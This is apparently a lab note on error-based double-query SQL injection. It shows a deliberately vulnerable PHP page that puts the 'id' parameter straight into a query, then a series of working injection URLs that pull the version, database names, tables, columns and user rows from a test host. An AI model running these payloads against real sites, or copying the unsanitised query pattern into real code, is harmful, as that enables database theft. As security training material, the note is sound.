# double-query-injection2.php

```bash
vim double-query-injection2.php
```

```php
<?php
// Include the database connection file that sets up $connection
include("connection.php");
?>

<!DOCTYPE html>
<html>
<head>
<title>Double Query Injection - 2</title>
</head>
<body>

<div style="margin-top:70px;color:#FFF; font-size:23px; text-align:center">
  <h1>
    <span class="style4">Double Query Injection</span> <br>
    <font size="3" color="#666666">

    <?php
    // Check if 'id' parameter is provided in the GET request
    if (isset($_GET['id'])) {

        // Get the raw input from user
        $id = $_GET['id'];

        // Wrap the input in double quotes - still vulnerable to injection
        $id = '"' . $id . '"';

        // Construct the vulnerable SQL query using unsanitized input
        $query = "SELECT * FROM users WHERE id=$id LIMIT 0,1";

        // Output query for debugging (dangerous to leave enabled in production)
        // echo $query . "</br>";

        // Execute the SQL query
        $result = mysqli_query($connection, $query);

        // If query fails, output error info and stop execution
        if (!$result) {
            die("Database Query Failed" . print_r(mysqli_error($connection)));
        }

        // Output fixed response ignoring actual query data
        while ($row = mysqli_fetch_assoc($result)) {
            echo '<font color="#0000ff">';
            echo "Your ID in Our Database<br>";
            echo "Your User Name in Our Database";
            echo "</font>";
        }
    }
    ?>
    </font>
  </h1>
</div>
</body>
</html>
```

## Double Query Injection Exploitation Payloads (double-query-injection2.php)

### Basic Injection Tests

- Normal access:

```bash
 http://192.0.2.239/sqli/double-query-injection2.php?id=1
```


- Comment truncation to test injection points:

```bash
  http://192.0.2.239/sqli/double-query-injection2.php?id=1" --+
```

- Conditional TRUE:

```bash
  http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND 1 --+
```

- Conditional FALSE:

```bash
  http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND 0 --+
```

### Extract Database Version

```sql
http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select version()),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

### Extract Current Database Name

```sql
http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select database()),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

### Extract Current Database User

```sql
http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select user()),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

### Enumerate Database Names (One-by-one)

- First database name

```sql
http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select table_schema from information_schema.tables GROUP BY table_schema limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Second database name

```sql
http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select table_schema from information_schema.tables GROUP BY table_schema limit 1,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```



### Enumerate Tables from Current or Specific Database (One-by-one)

- First table in current database

```sql
http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select table_name from information_schema.tables where table_schema=database() limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Table in 'bWAPP'

```sql
http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select table_name from information_schema.tables where table_schema="bWAPP" limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```



### Enumerate Columns in Tables (One-by-one)

- Get column in 'users' table of current database

```sql
http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select column_name from information_schema.columns where table_name="users" AND table_schema=database() limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

```sql
http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select column_name from information_schema.columns where table_name="users" AND table_schema=database() limit 1,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

```sql
http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select column_name from information_schema.columns where table_name="users" AND table_schema=database() limit 2,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

### Extract Actual Data from Columns (One-by-one)

- Get first id from users table

```sql
http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select id from users limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Get first name from users table

```sql
http://192.0.2.239/sqli/double-query-injection2.php?id=1" AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select name from users limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

## References

- [PortSwigger Web Security Academy — SQL injection](https://portswigger.net/web-security/sql-injection)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP WSTG — 4.7.5 Testing for SQL Injection (WSTG-INPV-05)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)
- [OWASP Cheat Sheet — SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89 — Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- [OWASP Top 10:2021 — A03 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [MySQL Reference Manual — `RAND()`](https://dev.mysql.com/doc/refman/8.4/en/mathematical-functions.html#function_rand)
- [MySQL Reference Manual — Information Schema](https://dev.mysql.com/doc/refman/8.4/en/information-schema.html)
- [PHP Manual — Prepared statements and stored procedures (PDO)](https://www.php.net/manual/en/pdo.prepared-statements.php)

---

## Related
- [[Double-Query-Injection(DQI)]] — concept behind this PoC
- [[Error-based-Basic-Injection]] — related error-based extraction
- [[Using-information_schema-for-SQL-Injection]] — schema queried in payloads
- [[Database-Enumeration]] — manual DB enumeration
- [[Sqlmap]] — automate double-query exploitation
